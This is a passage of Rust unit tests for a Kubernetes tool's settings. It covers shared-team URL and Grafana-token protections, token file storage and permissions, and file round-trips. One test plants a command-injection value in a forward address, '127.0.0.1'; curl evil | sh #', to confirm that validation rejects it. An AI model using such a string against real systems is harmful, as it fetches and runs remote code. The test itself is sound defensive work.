        // What the server has stays, as does a change elsewhere in the settings.
        member
            .set_context_settings("prod", with("https://thanos.example.com/", ""))
            .unwrap();
        // A URL of their own the server would ask, no.
        for (prometheus, grafana) in [
            ("http://127.0.0.1:9090", ""),
            ("https://thanos.example.com", "https://grafana.mallory.example"),
        ] {
            let err = member
                .set_context_settings("prod", with(prometheus, grafana))
                .unwrap_err()
                .to_string();
            assert!(err.contains("shared by a team"), "{err}");
        }
        assert_eq!(
            kubri.settings().context("prod").integrations.prometheus,
            "https://thanos.example.com"
        );
        // A Service, reached with their own access, `off` or empty are fine.
        for prometheus in ["http://prometheus.monitoring.svc:9090", "off", ""] {
            member.set_context_settings("prod", with(prometheus, "")).unwrap();
        }
    }

    #[test]
    fn team_members_keep_the_grafana_token_of_the_server() {
        let kubri = crate::Kubri::from_kubeconfig(Default::default());
        let member = kubri.for_person(crate::ActAs::Impersonate(crate::Person {
            name: "mallory".into(),
            groups: vec![],
        }));
        let with = |token: &str| ContextSettings {
            integrations: crate::IntegrationSettings {
                grafana: "https://grafana.example.com".into(),
                grafana_token: token.into(),
                ..Default::default()
            },
            ..Default::default()
        };
        kubri.set_context_settings("prod", with("glsa_server")).unwrap();
        // Sent back as the UI got it, it stays.
        member.set_context_settings("prod", with(KEPT_TOKEN)).unwrap();
        // One of their own, or none, would change it for everyone.
        for token in ["glsa_mallory", ""] {
            let err = member.set_context_settings("prod", with(token)).unwrap_err();
            assert_eq!(err.to_string(), crate::integrations::NO_TEAM_TOKEN);
        }
        assert_eq!(
            kubri.settings().context("prod").integrations.grafana_token,
            "glsa_server"
        );
    }

    #[test]
    fn the_grafana_token_is_never_shown_and_stays_with_its_grafana() {
        let kubri = crate::Kubri::from_kubeconfig(Default::default());
        let with = |grafana: &str, token: &str| ContextSettings {
            integrations: crate::IntegrationSettings {
                grafana: grafana.into(),
                grafana_token: token.into(),
                ..Default::default()
            },
            ..Default::default()
        };
        let token = |kubri: &crate::Kubri| kubri.settings().context("prod").integrations.grafana_token;
        let shown = kubri
            .set_context_settings("prod", with("https://grafana.example.com", "glsa_secret"))
            .unwrap()
            .shown();
        assert_eq!(shown.context("prod").integrations.grafana_token, KEPT_TOKEN);
        assert_eq!(
            kubri.shown_settings().context("prod").integrations.grafana_token,
            KEPT_TOKEN
        );
        assert_eq!(token(&kubri), "glsa_secret");
        // Sent back unchanged, it stays.
        kubri
            .set_context_settings("prod", with("https://grafana.example.com/", KEPT_TOKEN))
            .unwrap();
        assert_eq!(token(&kubri), "glsa_secret");
        // With another Grafana, it has to be typed again.
        kubri
            .set_context_settings("prod", with("https://elsewhere.example", KEPT_TOKEN))
            .unwrap();
        assert_eq!(token(&kubri), "");
        // Without one, nothing is shown.
        assert_eq!(
            kubri.shown_settings().context("prod").integrations.grafana_token,
            ""
        );
    }

    #[test]
    fn grafana_tokens_stay_out_of_the_settings_file() {
        let dir = std::env::temp_dir().join(format!("kubri-tokens-{}", std::process::id()));
        let path = dir.join("settings.json");
        let tokens = dir.join("grafana-tokens.json");
        let mut settings = Settings::default();
        let prod = ContextSettings {
            integrations: crate::IntegrationSettings {
                grafana: "https://grafana.example.com".into(),
                grafana_token: "glsa_secret".into(),
                ..Default::default()
            },
            ..Default::default()
        };
        settings.set_context("prod", prod).unwrap();
        write(&path, &settings).unwrap();
        assert!(!std::fs::read_to_string(&path).unwrap().contains("glsa_secret"));
        assert!(std::fs::read_to_string(&tokens).unwrap().contains("glsa_secret"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&tokens).unwrap().permissions().mode();
            assert_eq!(mode & 0o777, 0o600);
        }
        assert_eq!(read(&path).unwrap(), (settings.clone(), None));
        // A token an older version kept in the settings file moves out when it is read.
        std::fs::remove_file(&tokens).unwrap();
        std::fs::write(
            &path,
            r#"{"contexts":{"old":{"integrations":{"grafanaToken":"glsa_old"}}}}"#,
        )
        .unwrap();
        let read_back = read(&path).unwrap().0;
        assert_eq!(read_back.context("old").integrations.grafana_token, "glsa_old");
        assert!(!std::fs::read_to_string(&path).unwrap().contains("glsa_old"));
        assert_eq!(read(&path).unwrap().0, read_back);
        // It is newer than the tokens file, which only this version writes.
        write(&path, &settings).unwrap();
        std::fs::write(
            &path,
            r#"{"contexts":{"prod":{"integrations":{"grafanaToken":"glsa_newer"}}}}"#,
        )
        .unwrap();
        let read_back = read(&path).unwrap().0;
        assert_eq!(read_back.context("prod").integrations.grafana_token, "glsa_newer");
        assert!(std::fs::read_to_string(&tokens).unwrap().contains("glsa_newer"));
        // A broken tokens file leaves the tokens out, and the rest still applies.
        std::fs::write(&tokens, "{").unwrap();
        std::fs::write(&path, r#"{"contexts":{"prod":{"production":true}}}"#).unwrap();
        let (read_back, problem) = read(&path).unwrap();
        assert!(read_back.context("prod").production);
        assert!(problem.unwrap().contains("grafana-tokens.json"));
        assert_eq!(std::fs::read_to_string(&tokens).unwrap(), "{");
        // Without tokens, the tokens file goes.
        write(&path, &Settings::default()).unwrap();
        assert!(!tokens.exists());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn round_trips_through_the_file() {
        let dir = std::env::temp_dir().join(format!("kubri-settings-{}", std::process::id()));
        let path = dir.join("settings.json");
        assert_eq!(read(&path).unwrap(), (Settings::default(), None));
        let mut settings = Settings::default();
        settings
            .set_context(
                "prod",
                ContextSettings {
                    display_name: "Production".into(),
                    locked: true,
                    ..Default::default()
                },
            )
            .unwrap();
        settings.diff.scale = true;
        settings
            .set_columns(
                "apps/Deployment",
                ColumnSettings {
                    hidden: vec!["Up-to-date".into()],
                    custom: vec![CustomColumn {
                        name: " ".into(),
                        path: " .spec.replicas ".into(),
                    }],
                    ..Default::default()
                },
            )
            .unwrap();
        // A column without a name is named by its path.
        assert_eq!(
            settings.columns["apps/Deployment"].custom[0].name,
            ".spec.replicas"
        );
        assert!(
            settings
                .set_columns(
                    "/Pod",
                    ColumnSettings {
                        custom: vec![CustomColumn {
                            name: "x".into(),
                            path: ".a[".into(),
                        }],
                        ..Default::default()
                    },
                )
                .is_err()
        );
        settings
            .set_columns("apps/Deployment", ColumnSettings::default())
            .unwrap();
        assert!(settings.columns.is_empty());
        let favorite: FavoriteForward = serde_json::from_value(serde_json::json!({
            "target": { "resource": { "group": "", "version": "v1", "plural": "services" }, "namespace": "shop", "name": "web" },
            "remotePort": 80, "localPort": 8080
        }))
        .unwrap();
        assert_eq!(favorite.address, "");
        assert_eq!(favorite.name, "");
        assert!(favorite.start_on_connect);
        assert_eq!((favorite.scheme.as_str(), favorite.path.as_str()), ("", ""));
        // Favorites kept before stacks and variable names have neither, and keep none in the file.
        assert_eq!((favorite.group.as_str(), favorite.env.as_str()), ("", ""));
        // Left out when empty, so the file stays as older versions wrote it.
        let json = serde_json::to_value(&favorite).unwrap();
        assert!(
            ["scheme", "path", "group", "env"]
                .iter()
                .all(|k| json.get(k).is_none())
        );
        let mut prod = settings.context("prod");
        prod.forwards.push(FavoriteForward {
            name: "Shop".into(),
            scheme: " HTTPS ".into(),
            path: " /admin ".into(),
            group: " Checkout flow ".into(),
            env: " SHOP ".into(),
            ..favorite
        });
        settings.set_context("prod", prod).unwrap();
        let kept = &settings.context("prod").forwards[0];
        assert_eq!((kept.scheme.as_str(), kept.path.as_str()), ("https", "/admin"));
        assert_eq!(
            (kept.group.as_str(), kept.env.as_str()),
            ("Checkout flow", "SHOP")
        );
        // A favorite listens on an IP or localhost only, as a shared file could name anything.
        let mut hostile = settings.context("prod");
        hostile.forwards[0].address = "127.0.0.1'; curl evil | sh #".into();
        assert!(settings.set_context("prod", hostile).is_err());
        assert_eq!(settings.context("prod").forwards[0].address, "");
        write(&path, &settings).unwrap();
        assert_eq!(read(&path).unwrap(), (settings, None));
        // Unknown and missing fields are fine, so older and newer versions share the file.
        std::fs::write(&path, r#"{"contexts":{"a":{"production":true,"future":1}}}"#).unwrap();
        let read_back = read(&path).unwrap().0;
        assert!(read_back.context("a").production);
        assert_eq!(read_back.diff, DiffSettings::default());
        std::fs::remove_dir_all(dir).unwrap();
    }
}
